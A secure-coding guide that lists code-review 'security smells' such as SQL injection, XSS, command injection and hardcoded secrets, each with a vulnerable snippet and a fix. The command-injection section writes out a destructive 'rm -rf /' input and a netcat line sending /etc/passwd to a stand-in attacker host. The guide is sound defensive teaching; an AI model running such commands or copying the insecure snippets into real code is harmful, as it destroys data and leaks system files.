# Security Smells

Code patterns that frequently indicate security issues. If you see
these in a code review, stop and investigate. They are not bugs by
themselves, but they are the _shape_ of bugs.

## String-concatenated queries (SQL injection)

```ts
const query = `SELECT * FROM users WHERE id = ${userId}`
db.execute(query)
```

**Why it is a smell:** user input flows directly into a query. An
attacker can break out of the string and execute arbitrary SQL.

**Fix:** parameterized queries, ORMs, query builders. Never concatenate.

## String-concatenated HTML (XSS)

```ts
element.innerHTML = `<div>${userInput}</div>`
```

**Why it is a smell:** user input flows into the DOM. An attacker can
inject `<script>` tags.

**Fix:** use `textContent` for untrusted text, or a sanitization
library if you need to allow some HTML.

## `eval`, `new Function`, `setTimeout(string)`

```ts
eval(userInput)
setTimeout(userInput, 0)
```

**Why it is a smell:** arbitrary code execution. An attacker can run
any JavaScript they want.

**Fix:** use the function form (`setTimeout(fn, 0)`), structured
configuration objects, or domain-specific evaluators (math
expression parsers, etc.).

## String-concatenated shell commands (command injection)

```ts
exec(`ls ${userInput}`)
```

**Why it is a smell:** user input flows into a shell. An attacker can
inject `; rm -rf /` or `| nc attacker.com 1234 < /etc/passwd`.

**Fix:** use the array form (`exec(["ls", userInput])`) which does not
invoke a shell. Validate input strictly (allowlist, not blocklist).

## Hardcoded secrets

```ts
const apiKey = 'sk-1234567890abcdef'
const dbPassword = 'admin123'
```

**Why it is a smell:** secrets in source code end up in git history,
which is forever. Even if you delete the commit, the secret is out.

**Fix:** environment variables, secret managers (AWS Secrets Manager,
HashiCorp Vault), `.env` files (with `.env` in `.gitignore`).

## Disabled security features "temporarily"

```ts
app.use(csrf({ ignore: ['*'] })) // "we'll fix this later"
app.use(cors({ origin: '*' })) // "for the demo"
```

**Why it is a smell:** "temporarily" is forever. Every disabled
security feature is a vulnerability waiting for someone to notice.

**Fix:** do not disable security features "temporarily." If you
must, open a ticket with a deadline and link it from the code.

## `Math.random` for security purposes

```ts
const token = Math.random().toString(36)
```

**Why it is a smell:** `Math.random` is not cryptographically secure.
The output is predictable from internal state.

**Fix:** `crypto.randomBytes(32).toString('hex')` or
`crypto.randomUUID()`.

## Trusting client-side authorization

```ts
if (user.isAdmin) {
  showAdminButton()
}
```

**Why it is a smell:** the check is in the browser, where the user
controls everything. They can edit the JavaScript.

**Fix:** every authorization decision must be enforced on the server.
The client-side check is for UX (don't show buttons that won't work),
not security.

## Logging sensitive data

```ts
logger.info(`User logged in: ${password}`)
```

**Why it is a smell:** logs are aggregated, stored, and often visible
to more people than the original code. Passwords, tokens, PII should
never appear in logs.

**Fix:** structured logging with explicit fields, redact sensitive
fields at the logger level, never log the request body of auth
endpoints.

## "We will add auth later"

This is the most dangerous smell. Every "we'll add auth later" line
of code is technical debt that compounds. By the time you "add auth
later," the code is in production with users, and the migration is
months of work.

**Fix:** add auth from day one. Even a placeholder. "We have not
added auth yet" is a feature flag; "we have auth and it does not
check anything" is a starting point.
